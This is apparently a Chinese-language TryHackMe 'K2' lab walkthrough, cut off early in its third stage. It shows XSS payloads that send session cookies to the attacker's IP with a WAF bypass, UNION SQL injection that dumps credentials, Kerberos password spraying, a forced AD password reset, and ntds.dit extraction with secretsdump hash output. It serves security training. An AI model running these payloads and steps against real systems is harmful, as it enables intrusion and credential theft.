---
date: 2025-02-04T11:30:47+08:00
title : 'TryHackMe-K2'
categories:
  - Target Machine
tags:
  - tryhackme
---

一、Base Camp

```text
$ cat /etc/hosts
127.0.0.1        localhost
127.0.1.1        kali
10.10.146.193     k2.thm

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

$ nmap -sVC -O k2.thm -p 22,80 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-03 22:33 EST
Nmap scan report for k2.thm (10.10.110.55)
Host is up (0.35s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fb:52:02:e8:d9:4b:83:1a:52:c9:9c:b8:43:72:83:71 (RSA)
|   256 37:94:6e:99:c2:4f:24:56:fd:ac:77:e2:1b:ec:a0:9f (ECDSA)
|_  256 8f:3b:26:92:67:ec:cc:05:30:27:17:c5:df:9a:42:d2 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Dimension by HTML5 UP
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X
OS CPE: cpe:/o:linux:linux_kernel:4.15
OS details: Linux 4.15
Network Distance: 5 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ wfuzz -c --hh 13229 -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://k2.thm/ -H "Host:FUZZ.k2.thm"
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000024:   200        23 L     59 W       967 Ch      "admin"
000000114:   200        24 L     71 W       1083 Ch     "it"

$ cat /etc/hosts
127.0.0.1        localhost
127.0.1.1        kali
10.10.110.55    k2.thm admin.k2.thm it.k2.thm

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

![截图 1](assets/001.png)

```text
$ gobuster dir -u http://admin.k2.thm/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip
/login                (Status: 200) [Size: 967]
/logout               (Status: 302) [Size: 199] [--> /login]
/dashboard            (Status: 302) [Size: 199] [--> /login]

$ gobuster dir -u http://it.k2.thm/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip
/login                (Status: 200) [Size: 1083]
/register             (Status: 200) [Size: 1189]
/logout               (Status: 302) [Size: 199] [--> /login]
/dashboard            (Status: 302) [Size: 199] [--> /login
```

it.k2.thm 是一个票务系统

![截图 2](assets/002.png)

我们注册一个账号

```text
username: hacker
password: hacker
email: hacker@k2.thm
```

![截图 3](assets/003.png)

![截图 4](assets/004.png)

```text
https://jwt.io/
```

![截图 5](assets/005.png)

![截图 6](assets/006.png)

```text
<script src="http://10.17.44.13/title"></script>
<script src="http://10.17.44.13/desc"></script>
```

下面 XSS 同理

```text
$ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.10.146.193 - - [04/Feb/2025 21:26:02] code 404, message File not found
10.10.146.193 - - [04/Feb/2025 21:26:02] "GET /title HTTP/1.1" 404 -
10.10.146.193 - - [04/Feb/2025 21:26:02] code 404, message File not found
10.10.146.193 - - [04/Feb/2025 21:26:02] "GET /desc HTTP/1.1" 404 -
10.10.146.193 - - [04/Feb/2025 21:26:04] code 404, message File not found
10.10.146.193 - - [04/Feb/2025 21:26:04] "GET /title HTTP/1.1" 404 -
10.10.146.193 - - [04/Feb/2025 21:26:04] code 404, message File not found
10.10.146.193 - - [04/Feb/2025 21:26:04] "GET /desc HTTP/1.1" 404 -

<img src=x onerror=this.src="http://10.17.44.13/?c="+document.cookie>
```

![截图 7](assets/007.png)

发现有防火墙，绕过一下

```text
<script>var c='co'+'okie';document.location='http://10.17.44.13/?c='+document[c];</script>

$ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.10.146.193 - - [04/Feb/2025 21:34:02] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOGg.AKsySkqmkTBom7X5hHoltcIUN8s HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:34:04] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOHA.dCH3j6x7HLjzVPZw1407OD1rzU0 HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:34:06] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOHg.YLkeWFPLEYhb-7xAlu-K_qMpaKs HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:34:08] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOIA.keTVUvCRFnTqpsMKhjlbENlYt_4 HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:34:11] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOIw.ds-aAVkUMCthw98SHftiWMrmMT0 HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:35:02] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOVg.Nq82f7Ltx9NXqlBesv4wFSPOWHk HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:35:04] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOWA._5dVJd7xb3YOXUYklTT9FaHxBRc HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:35:06] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOWg.Ujdgyl9fLyCMXvb_v-lNoyyOLIA HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:35:09] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOXA.W1vzwvNNubH_wfvVpD4Jlvm4uhY HTTP/1.1" 200 -
10.10.146.193 - - [04/Feb/2025 21:35:11] "GET /?c=session=eyJhZG1pbl91c2VybmFtZSI6ImphbWVzIiwiaWQiOjEsImxvZ2dlZGluIjp0cnVlfQ.Z6LOXg.HigoiQcRO08aaM-Oj1vCVqHILx4 HTTP/1.1"200 -
```

测试一下，可以进来

![截图 8](assets/008.png)

![截图 9](assets/009.png)

输入一个 ' 直接报错，考虑 sql 注入

![截图 10](assets/010.png)

输入 ' OR  1 = 1 -- -

![截图 11](assets/011.png)

```text
' ||  1 = 1 -- -
```

![截图 12](assets/012.png)

```text
' UNION SELECT 1,2 --+
```

![截图 13](assets/013.png)

```text
' UNION SELECT 1,2,3 --+
```

![截图 14](assets/014.png)

```text
' UNION SELECT 1,2,@@version -- -
```

![截图 15](assets/015.png)

```text
8.0.33-0ubuntu0.20.04.2

' UNION SELECT 1,2,concat(DATABASE()) -- -
```

![截图 16](assets/016.png)

```text
ticketsite

' UNION SELECT 1,2,group_concat(schema_name) FROM information_schema.schemata -- -
```

![截图 17](assets/017.png)

```text
information_schema,performance_schema,ticketsite

' UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database() -- -
```

![截图 18](assets/018.png)

```text
admin_auth,auth_users,tickets

' UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_schema = database() and table_name ='admin_auth'-- -
```

![截图 19](assets/019.png)

```text
admin_password,admin_username,email,id

' UNION SELECT 1,2,group_concat(admin_username,':',admin_password) FROM admin_auth -- -
```

![截图 20](assets/020.png)

```text
james:Pwd@9tLNrC3!
rose:VrMAogdfxW!9
bob:PasSW0Rd321
steve:St3veRoxx32
cait:PartyAlLDaY!32
xu:L0v3MyDog!3!
ash:PikAchu!IshoesU!

$ ssh james@10.10.146.193
james@10.10.146.193's password:Pwd@9tLNrC3

james@k2:~$ cat user.txt
THM{9e04a7419a2b7a86163496271a8a95dd}

james@k2:~$ grep -E '/bin/(sh|bash|zsh|fish|dash)' /etc/passwd
root:x:0:0:root:/root:/bin/bash
rose:x:1001:1001:Rose Bud:/home/rose:/bin/bash
james:x:1002:1002:James Bold:/home/james:/bin/bash

james@k2:/var/log$ grep rose . -R 2>/dev/null
Binary file ./syslog.1 matches
Binary file ./wtmp matches
./nginx/access.log.1:10.0.2.51 - - [24/May/2023:22:17:17 +0000] "GET /login?username=rose&password=RdzQ7MSKt)fNaz3! HTTP/1.1" 200 1356 "http://admin.k2.thm/" "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0"
Binary file ./auth.log.1 matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/system.journal matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/system@0005fe7e2b32465c-7d66a049a32faed8.journal~ matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/system@159f205b9b1e4372bd0fa506460493d7-0000000000000001-00061019f02c36ea.journal matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/system@159f205b9b1e4372bd0fa506460493d7-00000000000008a6-0006137cd864e046.journal matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/system@0005fdf83e166296-cbc63c8eeec0c780.journal~ matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/system@00061019f033328c-ae9dbdfcbef0c307.journal~ matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/system@00062d5b7a768002-88e1f907066e35b7.journal~ matches
Binary file ./journal/2b60dbfa8ddd49838f19c6298b8eed0b/user-1001@7b4905769922424c88c87255c57d85d7-0000000000000476-0005fdf83fb2e40f.journal matches
```

发现一个密码 RdzQ7MSKt)fNaz3! ，尝试登录 rose 显示密码错误

后来发现直接就是 root 的

```text
$ ssh root@10.10.146.193
root@10.10.146.193's password: RdzQ7MSKt)fNaz3!
root@k2:~# id
uid=0(root) gid=0(root) groups=0(root)

root@k2:~# cat root.txt
THM{c6f684e3b1089cd75f205f93de9fe93d}

root@k2:~# cat /home/rose/.bash_history
sudo suvRMkaVgdfxhW!8
sudo su
```

所以下一个问题答案

```text
james:Pwd@9tLNrC3!,root:RdzQ7MSKt)fNaz3!,rose:vRMkaVgdfxhW!8
```

第一部分最后一个答案是

```text
James Bold,Rose Bud
```

在前面查看 /etc/passwd 已经得到

附录:admin_site 的 “app.py”，揭示了 SQL 注入

![截图 21](assets/021.png)

就 XSS 过滤器而言，“document.cookie” 是此 WAF 应该检测的唯一内容：

![截图 22](assets/022.png)

二、Middle Camp

```text
$ nmap -sVC -O k2.thm -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,7680,9389,49669,49674,49675,49677,49680,49714 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-04 23:25 EST
Nmap scan report for k2.thm (10.10.254.81)
Host is up (0.29s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        (generic dns response: NXDOMAIN)
| fingerprint-strings:
|   DNS-SD-TCP:
|     _services
|     _dns-sd
|     _udp
|     local
|     root-servers
|     nstld
|_    verisign-grs
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-02-05 04:25:38Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: k2.thm0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: k2.thm0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: K2
|   NetBIOS_Domain_Name: K2
|   NetBIOS_Computer_Name: K2SERVER
|   DNS_Domain_Name: k2.thm
|   DNS_Computer_Name: K2Server.k2.thm
|   DNS_Tree_Name: k2.thm
|   Product_Version: 10.0.17763
|_  System_Time: 2025-02-05T04:26:38+00:00
| ssl-cert: Subject: commonName=K2Server.k2.thm
| Not valid before: 2025-02-04T04:21:56
|_Not valid after:  2025-08-06T04:21:56
|_ssl-date: 2025-02-05T04:27:17+00:00; 0s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
7680/tcp  open  pando-pub?
9389/tcp  open  mc-nmf        .NET Message Framing
49669/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49675/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  msrpc         Microsoft Windows RPC
49680/tcp open  msrpc         Microsoft Windows RPC
49714/tcp open  msrpc         Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port53-TCP:V=7.95%I=7%D=2/4%Time=67A2E850%P=x86_64-pc-linux-gnu%r(DNS-S
SF:D-TCP,7B,"\0y\0\0\x80\x83\0\x01\0\0\0\x01\0\0\t_services\x07_dns-sd\x04
SF:_udp\x05local\0\0\x0c\0\x01\0\0\x06\0\x01\0\x01\x06i\0@\x01a\x0croot-se
SF:rvers\x03net\0\x05nstld\x0cverisign-grs\x03com\0x\xb3\[\xf1\0\0\x07\x08
SF:\0\0\x03\x84\0\t:\x80\0\x01Q\x80");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
Aggressive OS guesses: Windows Server 2019 (97%), Microsoft Windows 10 1903 - 21H1 (91%)
No exact OS matches for host (test conditions non-ideal).
Service Info: Host: K2SERVER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2025-02-05T04:26:41
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
10.10.254.81    k2.thm K2Server.k2.thm

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

![截图 23](assets/023.png)

```text
Use all of the information gathered from your previous findings in order to keep making your way to the top.
```

所以我们建立一个字典

```text
$ ./username-anarchy James Bold > ~/user.dir && ./username-anarchy Rose Bud >> ~/user.dir
$ cat user.dir
james
jamesbold
james.bold
jamesbol
jamebold
jamesb
j.bold
jbold
bjames
b.james
boldj
bold
bold.j
bold.james
jb
rose
rosebud
rose.bud
roseb
r.bud
rbud
brose
b.rose
budr
bud
bud.r
bud.rose
rb

$ ./kerbrute_linux_amd64 userenum ~/user.dir --domain k2.thm --dc 10.10.254.81
2025/02/04 23:49:36 >  Using KDC(s):
2025/02/04 23:49:36 >   10.10.254.81:88

2025/02/04 23:49:36 >  [+] VALID USERNAME:       j.bold@k2.thm
2025/02/04 23:49:36 >  [+] VALID USERNAME:       r.bud@k2.thm
2025/02/04 23:49:37 >  Done! Tested 28 usernames (2 valid) in 1.164 seconds
```

利用前面的信息做一个密码字典

```text
$ cat pass.dir
Pwd@9tLNrC3!
VrMAogdfxW!9
PasSW0Rd321
St3veRoxx32
PartyAlLDaY!32
L0v3MyDog!3!
PikAchu!IshoesU!
RdzQ7MSKt)fNaz3!
vRMkaVgdfxhW!8

$ ./kerbrute_linux_amd64 bruteuser --dc K2Server.k2.thm -d k2.thm ~/pass.dir r.bud
2025/02/05 00:01:27 >  Using KDC(s):
2025/02/05 00:01:27 >   K2Server.k2.thm:88

2025/02/05 00:01:28 >  [+] VALID LOGIN:  r.bud@k2.thm:vRMkaVgdfxhW!8
2025/02/05 00:01:28 >  Done! Tested 9 logins (1 successes) in 1.166 seconds

$ crackmapexec smb 10.10.254.81 -d 'K2Server.k2.thm'  -u 'r.bud' -p 'vRMkaVgdfxhW!8' --shares
SMB         10.10.254.81    445    K2SERVER         [*] Windows 10 / Server 2019 Build 17763 x64 (name:K2SERVER) (domain:K2Server.k2.thm) (signing:True) (SMBv1:False)
SMB         10.10.254.81    445    K2SERVER         [+] K2Server.k2.thm\r.bud:vRMkaVgdfxhW!8
SMB         10.10.254.81    445    K2SERVER         [+] Enumerated shares
SMB         10.10.254.81    445    K2SERVER         Share           Permissions     Remark
SMB         10.10.254.81    445    K2SERVER         -----           -----------     ------
SMB         10.10.254.81    445    K2SERVER         ADMIN$                          Remote Admin
SMB         10.10.254.81    445    K2SERVER         C$                              Default share
SMB         10.10.254.81    445    K2SERVER         IPC$            READ            Remote IPC
SMB         10.10.254.81    445    K2SERVER         NETLOGON        READ            Logon server share
SMB         10.10.254.81    445    K2SERVER         SYSVOL          READ            Logon server share

$ crackmapexec winrm 10.10.254.81 -d 'K2Server.k2.thm'  -u 'r.bud' -p 'vRMkaVgdfxhW!8'
HTTP        10.10.254.81    5985   10.10.254.81     [*] http://10.10.254.81:5985/wsman
WINRM       10.10.254.81    5985   10.10.254.81     [+] K2Server.k2.thm\r.bud:vRMkaVgdfxhW!8 (Pwn3d!)

$ evil-winrm -i 10.10.254.81 -u 'r.bud' -p 'vRMkaVgdfxhW!8'
*Evil-WinRM* PS C:\Users\r.bud\Documents> whoami
k2\r.bud

*Evil-WinRM* PS C:\Users\r.bud\Documents> dir


    Directory: C:\Users\r.bud\Documents


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        1/29/2024   7:07 PM            327 notes.txt
-a----        1/29/2024   7:09 PM            349 note_to_james.txt


*Evil-WinRM* PS C:\Users\r.bud\Documents> type notes.txt
Done:
1. Note was sent and James has already performed the required action. They have informed me that they kept the base password the same, they just added two more characters to meet the criteria. It is easier for James to remember it that way.

2. James's password meets the criteria.

Pending:
1. Give James Remote Access.
*Evil-WinRM* PS C:\Users\r.bud\Documents> type note_to_james.txt
Hello James:

Your password "rockyou" was found to only contain alphabetical characters. I have removed your Remote Access for now.

At the very least adhere to the new password policy:
1. Length of password must be in between 6-12 characters
2. Must include at least 1 special character
3. Must include at least 1 number between the range of 0-999



$ cat cre_passwd.py
import itertools

# Define the base password
base_password = "rockyou"

# Define the range of numbers and special characters to be added
numbers = '0123456789'
special_chars = '!@#$%^&*'

# Generate all combinations of numbers and special characters
combinations = list(itertools.product(numbers, special_chars))

# Generate all possibilities by adding the number and special character before or after the base password
passwords = []

for num, special in combinations:
    # Add number and special character before the base password
    passwords.append(f"{num}{special}{base_password}")
    passwords.append(f"{special}{num}{base_password}")

    # Add number and special character after the base password
    passwords.append(f"{base_password}{num}{special}")
    passwords.append(f"{base_password}{special}{num}")

# Print out all generated passwords
for password in passwords:
    print(password)

$ python3 cre_passwd.py
$ ./kerbrute_linux_amd64 bruteuser --dc K2Server.k2.thm -d k2.thm pass2.dir j.bold
2025/02/05 00:13:29 >  Using KDC(s):
2025/02/05 00:13:29 >   K2Server.k2.thm:88

2025/02/05 00:13:56 >  [+] VALID LOGIN:  j.bold@k2.thm:#8rockyou
2025/02/05 00:14:01 >  Done! Tested 291 logins (1 successes) in 32.156 seconds

$ evil-winrm -i 10.10.254.81 -u 'j.bold' -p '#8rockyou'
Error: Exiting with code 1
```

看起来 j.bold 并没有开启远程访问

```text
$ sudo dnschef --fakeip 10.10.254.81
$ bloodhound-python -d k2.thm -c All -u 'j.bold' -p '#8rockyou' -dc k2.thm -ns 127.0.0.1
$ sudo neo4j start
Directories in use:
home:         /usr/share/neo4j
config:       /usr/share/neo4j/conf
logs:         /etc/neo4j/logs
plugins:      /usr/share/neo4j/plugins
import:       /usr/share/neo4j/import
data:         /etc/neo4j/data
certificates: /usr/share/neo4j/certificates
licenses:     /usr/share/neo4j/licenses
run:          /var/lib/neo4j/run
Starting Neo4j.
Started neo4j (pid:15611). It is available at http://localhost:7474
There may be a short delay until the server is ready.

(neo4j neo4j@@)
$ bloodhound
```

![截图 24](assets/024.png)

分析一下

```text
$ net rpc password "j.smith" "newP@ssword2022" -U "k2.thm"/"j.bold"%"#8rockyou" -S "k2.thm"
$ evil-winrm -i 10.10.12.121 -u 'j.smith' -p 'newP@ssword2022'

*Evil-WinRM* PS C:\Users\j.smith\Desktop> type user.txt
THM{3e5a19a9ba91881f4d7852d92126a97f}

*Evil-WinRM* PS C:\Users\j.smith\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

j.smith 启用了 “SeBackupPrivilege” 和 “SeRestorePrivilege”，这意味着我们应该能够创建 ntds.dit 文件的副本并将其解压缩，以便我们可以检查它并获取管理员的哈希值

```text
$ cat priv.dsh
set context persistent nowriters
add volume c: alias priv
create
expose %priv% z:
```

脚本功能说明：

此 Diskpart 脚本 用于创建一个 持久的、只读的卷影副本（即系统快照），并将该副本挂载为 Z: 驱动器。以下是逐行解析：

```text
1. set context persistent nowriters
```

作用：配置卷影副本的创建参数。

persistent（持久模式）：确保快照在脚本执行后仍然保留，不会自动删除。

nowriters（无写入模式）：在创建快照时，暂时冻结对原卷（C:）的写入操作，保证数据一致性。

```text
2. add volume c: alias priv
```

作用：指定需要创建快照的目标卷。

C:：对系统盘（C: 盘）进行操作。

alias priv：为这个快照分配一个别名 priv，便于后续引用。

```text
3. create
```

作用：触发 卷影副本（Volume Shadow Copy） 的创建。

系统会在后台生成 C: 盘的只读快照，所有文件状态将被锁定在此时刻。

```text
4. expose %priv% z:
```

作用：将快照挂载为新的驱动器。

%priv%：引用之前创建的别名 priv，指向快照。

Z:：将快照挂载到 Z: 盘符，用户可像访问普通磁盘一样浏览快照中的文件。

实际用途

数据备份与恢复：通过 Z: 盘访问 C: 盘的历史文件版本，即使原文件被删除或修改。

锁定文件访问：读取被其他程序独占打开的文件（如数据库、日志文件）。

系统维护：在系统运行时安全备份关键数据。

```text
$ unix2dos priv.dsh
```

unix2dos: 正在转换文件 priv.dsh 为DOS格式...

```text
*Evil-WinRM* PS C:\Users\j.smith\Documents> mkdir C:\Temp


    Directory: C:\


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        2/18/2025   4:38 AM                Temp


*Evil-WinRM* PS C:\Users\j.smith\Documents> cd C:\Temp
*Evil-WinRM* PS C:\Temp> diskshadow /s C:\Users\j.smith\Documents\priv.dsh
Microsoft DiskShadow version 1.0
Copyright (C) 2013 Microsoft Corporation
On computer:  K2SERVER,  2/18/2025 4:38:19 AM

-> set context persistent nowriters
-> add volume c: alias priv
-> create
Alias priv for shadow ID {8ee92518-d6c5-4ded-9be9-543172ccc987} set as environment variable.
Alias VSS_SHADOW_SET for shadow set ID {df0a2d20-1ea6-4c6a-a52f-0c1ed0addd73} set as environment variable.

Querying all shadow copies with the shadow copy set ID {df0a2d20-1ea6-4c6a-a52f-0c1ed0addd73}

        * Shadow copy ID = {8ee92518-d6c5-4ded-9be9-543172ccc987}               %priv%
                - Shadow copy set: {df0a2d20-1ea6-4c6a-a52f-0c1ed0addd73}       %VSS_SHADOW_SET%
                - Original count of shadow copies = 1
                - Original volume name: \\?\Volume{19127295-0000-0000-0000-100000000000}\ [C:\]
                - Creation time: 2/18/2025 4:38:20 AM
                - Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
                - Originating machine: K2Server.k2.thm
                - Service machine: K2Server.k2.thm
                - Not exposed
                - Provider ID: {b5946137-7b9f-4925-af80-51abd60b20d5}
                - Attributes:  No_Auto_Release Persistent No_Writers Differential

Number of shadow copies listed: 1
-> expose %priv% z:
-> %priv% = {8ee92518-d6c5-4ded-9be9-543172ccc987}
The shadow copy was successfully exposed as z:\.
->
*Evil-WinRM* PS C:\Temp> robocopy /b z:\windows\ntds . ntds.dit

-------------------------------------------------------------------------------
   ROBOCOPY     ::     Robust File Copy for Windows
-------------------------------------------------------------------------------

  Started : Tuesday, February 18, 2025 4:38:25 AM
   Source : z:\windows\ntds\
     Dest : C:\Temp\

    Files : ntds.dit

  Options : /DCOPY:DA /COPY:DAT /B /R:1000000 /W:30

------------------------------------------------------------------------------

                           1    z:\windows\ntds\
            New File              16.0 m        ntds.dit

------------------------------------------------------------------------------

               Total    Copied   Skipped  Mismatch    FAILED    Extras
    Dirs :         1         0         1         0         0         0
   Files :         1         1         0         0         0         0
   Bytes :   16.00 m   16.00 m         0         0         0         0
   Times :   0:00:00   0:00:00                       0:00:00   0:00:00


   Speed :            82646384 Bytes/sec.
   Speed :            4729.064 MegaBytes/min.
   Ended : Tuesday, February 18, 2025 4:38:26 AM

*Evil-WinRM* PS C:\Temp> reg save hklm\system C:\Temp\System
The operation completed successfully.

*Evil-WinRM* PS C:\Temp> dir


    Directory: C:\Temp


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        2/18/2025   4:38 AM            614 2025-02-18_4-38-20_K2SERVER.cab
-a----        2/18/2025   2:52 AM       16777216 ntds.dit
-a----        2/18/2025   4:38 AM       17244160 System

*Evil-WinRM* PS C:\Temp> download ntds.dit
*Evil-WinRM* PS C:\Temp> download System

$ impacket-secretsdump -system System -ntds ntds.dit local
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x36c8d26ec0df8b23ce63bcefa6e2d821
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: d8f39992e781a47dd20691c5d097062e
[*] Reading and decrypting hashes from ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9545b61858c043477c350ae86c37b32f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
K2SERVER$:1008:aad3b435b51404eeaad3b435b51404ee:66792fa960681a5703900470dc38a173:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:52931bd82602fbebae7b2797b8e6d662:::
r.bud:1113:aad3b435b51404eeaad3b435b51404ee:dcf0d8694be31b7bbd835aa23b185979:::
j.bold:1114:aad3b435b51404eeaad3b435b51404ee:4c539059ae3310237a06f91c90fd395d:::
j.smith:1115:aad3b435b51404eeaad3b435b51404ee:fec9ab085c1d876f0187cdb621464aa3:::
[*] Kerberos keys from ntds.dit
Administrator:aes256-cts-hmac-sha1-96:15cf0a0cd0bc5aba8be271dd3beec499b0dd37ef1c4e77fc0506ed490f132a47
Administrator:aes128-cts-hmac-sha1-96:440442038131f232482d2e7ad57cab26
Administrator:des-cbc-md5:02268c98436879d3
K2SERVER$:aes256-cts-hmac-sha1-96:fcd4ea11d6b9004551d7e27a21773b3a74e513dbfebede08a137473c23abe596
K2SERVER$:aes128-cts-hmac-sha1-96:bd02997337896362d94591af700f3685
K2SERVER$:des-cbc-md5:d62052baf73292ea
krbtgt:aes256-cts-hmac-sha1-96:f1c9d0e6080699ab0e83f4e0346bdb543069377c6624a6481f7df3869b01d355
krbtgt:aes128-cts-hmac-sha1-96:fb5449ed6de55b41fd2de59b6735c93d
krbtgt:des-cbc-md5:4f29b5efa8f2a292
r.bud:aes256-cts-hmac-sha1-96:6c5bae5487134aab074b5e355cad6c5eaf6d5c36eef3fca4ae7735c167d78be2
r.bud:aes128-cts-hmac-sha1-96:f26651c80f9234f704164e41dcc5ddc7
r.bud:des-cbc-md5:8954041a978f02a8
j.bold:aes256-cts-hmac-sha1-96:54cdd00d219c64046d2e8a09d296fb6e41e415d540bd1e49d4478bb38684cd18
j.bold:aes128-cts-hmac-sha1-96:f313e3c88f360fb3ffb13accf22f56a8
j.bold:des-cbc-md5:5dea29dfb5ef894a
j.smith:aes256-cts-hmac-sha1-96:bf46f30ae7b30fa36e9e575351394011cb1dad127aeb4f663773391f91d99f14
j.smith:aes128-cts-hmac-sha1-96:d240bb40b98dc4e942134273166a957a
j.smith:des-cbc-md5:ce0797fde6ef92e5
[*] Cleaning up...

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
THM{a7e9c8149fec53865eff983143b1f5ba}
```

三、The Summit

```text
$ nmap -p- 10.10.16.42 -o nmapscan/ports
$ ports=$(grep open nmapscan/ports | awk -F '/' '{print $1}' | paste -sd ',')
$ nmap -sVC -O 10.10.16.42 -p $ports -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-18 01:17 EST
Nmap scan report for 10.10.16.42
Host is up (0.44s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        (generic dns response: NXDOMAIN)
| fingerprint-strings:
